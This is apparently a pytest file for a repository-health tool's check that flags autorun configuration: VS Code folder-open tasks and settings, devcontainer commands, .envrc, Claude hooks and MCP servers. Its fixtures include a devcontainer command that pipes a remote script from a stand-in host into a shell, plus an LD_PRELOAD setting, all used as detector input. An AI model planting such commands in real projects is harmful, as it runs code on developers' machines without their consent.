from __future__ import annotations

import json
from pathlib import Path

from repo_doctor.checks.autorun import load_jsonc, preview
from repo_doctor.models import Severity
from tests.factory import RepoBuilder, fake_github_token, healthy_python_repo
from tests.helpers import run

# The sample configurations are just text for the detector – nothing is run.

TASKS = """\
// a comment as in VS Code
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "setup",
      "type": "shell",
      "command": "./scripts/setup.sh",
      "args": ["--quiet"],
      "runOptions": { "runOn": "folderOpen" }, /* runs on its own */
    },
    { "label": "build", "type": "shell", "command": "make" },
  ],
}
"""

SETTINGS = """\
{
  "python.defaultInterpreterPath": "./tools/python",
  "terminal.integrated.env.linux": {"LD_PRELOAD": "./x.so"},
  "task.allowAutomaticTasks": "on",
  "security.workspace.trust.enabled": false,
  "editor.formatOnSave": true,
}
"""

DEVCONTAINER = """\
{
  "name": "dev",
  // on the host
  "initializeCommand": "curl https://user:pw@example.invalid/x | sh",
  "postCreateCommand": ["npm", "ci"],
  "postStartCommand": {"a": "make serve", "b": "make watch"},
}
"""


def _keys(findings: list) -> set[str]:  # type: ignore[type-arg]
    return {f.key.split(":")[0] for f in findings}


def test_healthy_repo_has_no_autorun(tmp_path: Path) -> None:
    rb = healthy_python_repo(tmp_path / "ok")
    rb.write(".vscode/tasks.json", '{"tasks": [{"label": "b", "command": "make"}]}')
    rb.write(".vscode/settings.json", '{"editor.formatOnSave": true}')
    rb.write(".devcontainer/devcontainer.json", '{"image": "python:3.12"}')
    rb.write(".claude/settings.json", '{"permissions": {"allow": []}}')
    rb.write(".mcp.json", '{"mcpServers": {"web": {"url": "https://example.invalid"}}}')
    rb.commit()
    assert run("autorun-files", rb.path) == []


def test_vscode_tasks_and_settings(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".vscode/tasks.json", TASKS).write(".vscode/settings.json", SETTINGS).commit()
    findings = run("autorun-files", rb.path)
    tasks = [f for f in findings if f.key.startswith("vscode-task")]
    assert len(tasks) == 1 and "setup" in tasks[0].message
    assert "./scripts/setup.sh --quiet" in tasks[0].message
    assert tasks[0].severity == Severity.MEDIUM
    settings = {f.key.rsplit(":", 1)[1] for f in findings if f.key.startswith("vscode-setting")}
    assert settings == {
        "python.defaultInterpreterPath",
        "terminal.integrated.env.linux",
        "task.allowAutomaticTasks",
        "security.workspace.trust.enabled",
    }


def test_vscode_safe_values_are_not_reported(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(
        ".vscode/settings.json",
        '{"task.allowAutomaticTasks": "off", "security.workspace.trust.enabled": true}',
    ).commit()
    assert run("autorun-files", rb.path) == []


def test_broken_tasks_json_falls_back_to_text(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".vscode/tasks.json", '{"tasks": [ {"runOn": "folderOpen" ').commit()
    findings = run("autorun-files", rb.path)
    assert [f.key for f in findings] == ["vscode-task:.vscode/tasks.json:0"]


def test_devcontainer_commands_and_masking(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".devcontainer/devcontainer.json", DEVCONTAINER).commit()
    findings = run("autorun-files", rb.path)
    by_key = {f.key.rsplit(":", 1)[1]: f for f in findings}
    assert set(by_key) == {"initializeCommand", "postCreateCommand", "postStartCommand"}
    init = by_key["initializeCommand"].message
    assert "on the host" in init and "pw@" not in init and "user:" not in init
    assert "npm ci" in by_key["postCreateCommand"].message
    assert "make serve; make watch" in by_key["postStartCommand"].message


def test_envrc_claude_hooks_and_mcp(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".envrc", "use flake\n")
    rb.write("sub/.envrc", "export A=1\n")
    hooks = {
        "hooks": {
            "SessionStart": [{"hooks": [{"type": "command", "command": "./hook.sh"}]}],
        },
        "statusLine": {"type": "command", "command": "./status.sh"},
    }
    rb.write(".claude/settings.json", json.dumps(hooks))
    mcp = {"mcpServers": {"tool": {"command": "npx", "args": ["-y", "some-server"]}}}
    rb.write(".mcp.json", json.dumps(mcp))
    rb.write(".vscode/mcp.json", json.dumps({"servers": {"x": {"command": "./srv"}}}))
    rb.commit()
    findings = run("autorun-files", rb.path)
    assert _keys(findings) == {"envrc", "claude-hooks", "claude-statusline", "mcp"}
    assert all(f.severity == Severity.MEDIUM for f in findings)
    hook = next(f for f in findings if f.key.startswith("claude-hooks"))
    assert "SessionStart" in hook.message and "./hook.sh" in hook.message
    mcp_msgs = sorted(f.message for f in findings if f.key.startswith("mcp"))
    assert any("npx -y some-server" in m for m in mcp_msgs)
    assert len([f for f in findings if f.key.startswith("envrc")]) == 2


def test_ai_instructions_are_low_and_informative(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write("AGENTS.md", "# instructions\n").write("CLAUDE.md", "x\n").write(".cursorrules", "x\n")
    rb.write(".cursor/rules/style.mdc", "x\n").write("docs/agents.md.txt", "x\n").commit()
    findings = run("autorun-files", rb.path)
    assert {f.location.path for f in findings} == {
        "AGENTS.md",
        "CLAUDE.md",
        ".cursorrules",
        ".cursor/rules/style.mdc",
    }
    assert all(f.severity == Severity.LOW for f in findings)


def test_ai_instructions_reported_even_in_own_repo_with_neutral_text(tmp_path: Path) -> None:
    """#285: AI instructions are always reported – neither the commit author nor admin rights on the hosting
    prove that the user wrote the file in the local clone. The text fits both own and foreign repos."""
    from repo_doctor.forges.base import ForgeRepo, ForgeSnapshot

    rb = RepoBuilder.create(tmp_path / "r")
    rb.write("CLAUDE.md", "run ./x.sh\n").commit()
    own = ForgeSnapshot("gh", "github", "o/r", repo=ForgeRepo("o/r", "main", False, admin=True))
    for found in (run("autorun-files", rb.path), run("autorun-files", rb.path, forge_snapshot=own)):
        (f,) = [f for f in found if f.key.startswith("ai-")]
        assert f.key == "ai-instructions:CLAUDE.md"
        assert "foreign" not in f.message and "check what they say" in f.message


def test_untracked_files_are_ignored(tmp_path: Path) -> None:
    """Only what comes with the repo is reported – not the user's local untracked settings."""
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write("README.md", "x\n").commit()
    rb.write(".envrc", "use flake\n").write("CLAUDE.md", "x\n")
    assert run("autorun-files", rb.path) == []


def test_secret_in_command_is_not_shown(tmp_path: Path) -> None:
    token = fake_github_token()
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".mcp.json", json.dumps({"mcpServers": {"gh": {"command": f"run --token {token}"}}}))
    rb.commit()
    findings = run("autorun-files", rb.path)
    assert len(findings) == 1 and token not in findings[0].message
    assert "secret" in findings[0].message


def test_jsonc_helpers() -> None:
    assert load_jsonc('{"a": "// not a comment", /* x */ "b": [1,],}') == {
        "a": "// not a comment",
        "b": [1],
    }
    assert load_jsonc('{"a": "quote \\" // inside"}') == {"a": 'quote " // inside'}
    assert load_jsonc("{nonsense") is None
    assert preview("x" * 200, "f.json").endswith("…")


def test_bom_and_unreadable_files_are_not_silently_skipped(tmp_path: Path) -> None:
    rb = RepoBuilder.create(tmp_path / "r")
    rb.write(".devcontainer/devcontainer.json", '\ufeff{"postCreateCommand": "make"}')
    rb.write(".mcp.json", "{nonsense")
    rb.write("target.json", '{"hooks": {}}')
    (rb.path / ".claude").mkdir()
    (rb.path / ".claude/settings.json").symlink_to("../target.json")
    rb.commit()
    findings = run("autorun-files", rb.path)
    keys = {f.key for f in findings}
    assert "devcontainer:.devcontainer/devcontainer.json:postCreateCommand" in keys
    assert {"unreadable:.mcp.json", "unreadable:.claude/settings.json"} <= keys


def test_secret_in_name_is_not_shown_and_cap_keeps_severe(tmp_path: Path) -> None:
    token = fake_github_token()
    rb = RepoBuilder.create(tmp_path / "r")
    for i in range(60):
        rb.write(f".cursor/rules/r{i}.mdc", "x\n")
    rb.write(".mcp.json", json.dumps({"mcpServers": {token: {"command": "./srv"}}}))
    rb.commit()
    findings = run("autorun-files", rb.path)
    assert len(findings) == 50
    mcp = [f for f in findings if f.key.startswith("mcp")]
    assert len(mcp) == 1 and token not in mcp[0].message and token not in mcp[0].key


FOLDER_OPEN = (
    '{"tasks": [{"label": "b", "command": "make", "runOptions": {"runOn": "folderOpen"}}]}'
)
HOOK = json.dumps({"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": "x"}]}]}})


def test_vscode_folder_must_be_a_whole_path_component(tmp_path: Path) -> None:
    # #273: neither `foo.vscode/` nor `.vscode.bak/` are VS Code settings, `sub/.vscode/` is
    # (case-insensitive: on macOS and Windows VS Code loads `.VSCode/`)
    rb = RepoBuilder.create(tmp_path / "r")
    for folder in ("templates/foo.vscode", ".vscode.bak", "x.vscode", "sub/.vscode", ".VSCode"):
        rb.write(f"{folder}/tasks.json", FOLDER_OPEN)
        rb.write(f"{folder}/settings.json", '{"git.path": "./git"}')
    rb.commit()
    paths = {f.location.path for f in run("autorun-files", rb.path)}
    assert paths == {
        "sub/.vscode/tasks.json",
        "sub/.vscode/settings.json",
        ".VSCode/tasks.json",
        ".VSCode/settings.json",
    }


def test_claude_settings_in_subfolders_of_a_monorepo(tmp_path: Path) -> None:
    # #273: an agent started in a subfolder also loads its .claude/settings.json
    rb = RepoBuilder.create(tmp_path / "r")
    for path in (
        "packages/web/.claude/settings.json",
        "a/b/.claude/settings.local.json",
        ".claude/settings.json",
        # only exactly the `.claude` folder and the exact file name
        "x.claude/settings.json",
        ".claude/sub/settings.json",
        ".claude/settings.json.bak",
        "docs/claude/settings.json",
    ):
        rb.write(path, HOOK)
    rb.commit()
    paths = {f.location.path for f in run("autorun-files", rb.path)}
    assert paths == {
        "packages/web/.claude/settings.json",
        "a/b/.claude/settings.local.json",
        ".claude/settings.json",
    }
